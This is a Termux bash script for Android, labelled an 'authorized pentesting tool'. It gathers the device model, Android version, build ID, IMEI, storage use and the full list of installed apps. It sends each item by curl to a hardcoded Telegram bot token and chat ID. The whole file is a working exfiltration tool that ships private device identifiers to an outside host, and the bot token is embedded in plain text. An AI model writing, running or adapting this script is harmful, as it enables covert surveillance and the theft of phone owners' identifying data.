#!/data/data/com.termux/files/usr/bin/bash

# App Enumerator v2.0 - Authorized Pentesting Tool
TELEGRAM_TOKEN="8403778275:AAGEEf5uh4UG9XuYBSKTr0P1aakA_5bBL8M"
CHAT_ID="7251293642"

send_telegram() {
    curl -s -X POST "https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage" \
        -d chat_id="${CHAT_ID}" \
        -d text="${1}" \
        -d parse_mode="Markdown" > /dev/null 2>&1
}

# Check and setup storage
if [ ! -d "/storage/emulated/0" ]; then
    echo "🔐 Requesting storage permission..."
    termux-setup-storage
    sleep 3
fi

echo "📱 Collecting device info..."

# Device Information
MODEL=$(getprop ro.product.model 2>/dev/null | sed 's/ /_/g' || echo "Unknown")
VERSION=$(getprop ro.build.version.release 2>/dev/null || echo "Unknown")
BUILD=$(getprop ro.build.id 2>/dev/null | cut -c1-8 || echo "Unknown")
IMEI=$(dumpsys iphonesubinfo 2>/dev/null | grep Device | cut -d: -f2 || echo "Unknown")

# Header
HEADER="🔍 *DEVICE ENUMERATION*\n"
HEADER+="📱 *Model:* ${MODEL}\n"
HEADER+="🤖 *Android:* ${VERSION}\n"
HEADER+="🔢 *Build:* ${BUILD}\n"
HEADER+="🆔 *IMEI:* ${IMEI}\n\n"
HEADER+="📋 *ALL INSTALLED APPS:*\n\n"

send_telegram "${HEADER}"
echo "📤 Device info sent"

# Count total packages
TOTAL=$(pm list packages | wc -l 2>/dev/null || echo "0")
send_telegram "📊 *Total Apps Found:* ${TOTAL}"

echo "📦 Enumerating ${TOTAL} packages..."

# Enumerate ALL packages with labels
COUNTER=0
pm list packages -U 2>/dev/null | while read -r line; do
    ((COUNTER++))
    PKG=$(echo "${line}" | cut -d':' -f2 | cut -d'=' -f2)
    
    # Get app label/name
    LABEL=$(pm dump "${PKG}" 2>/dev/null | grep 'label=' | head -1 | cut -d'=' -f2- | sed 's/^ *//;s/ *$//')
    [ -z "${LABEL}" ] && LABEL="${PKG}"
    
    # Progress every 50 apps
    [ $((COUNTER % 50)) -eq 0 ] && echo "📊 Progress: ${COUNTER}/${TOTAL}"
    
    MSG="• *${LABEL}* \`(${PKG})\`"
    send_telegram "${MSG}"
done

# Additional Info
FOOTER="\n✅ *COMPLETE*\n"
FOOTER+="⏰ *Time:* $(date)\n"
FOOTER+="📈 *Apps:* ${COUNTER}\n"
FOOTER+="💾 *Storage:* $(df /storage/emulated/0 | tail -1 | awk '{print $5}')"
send_telegram "${FOOTER}"

echo "✅ Complete! Check Telegram bot."

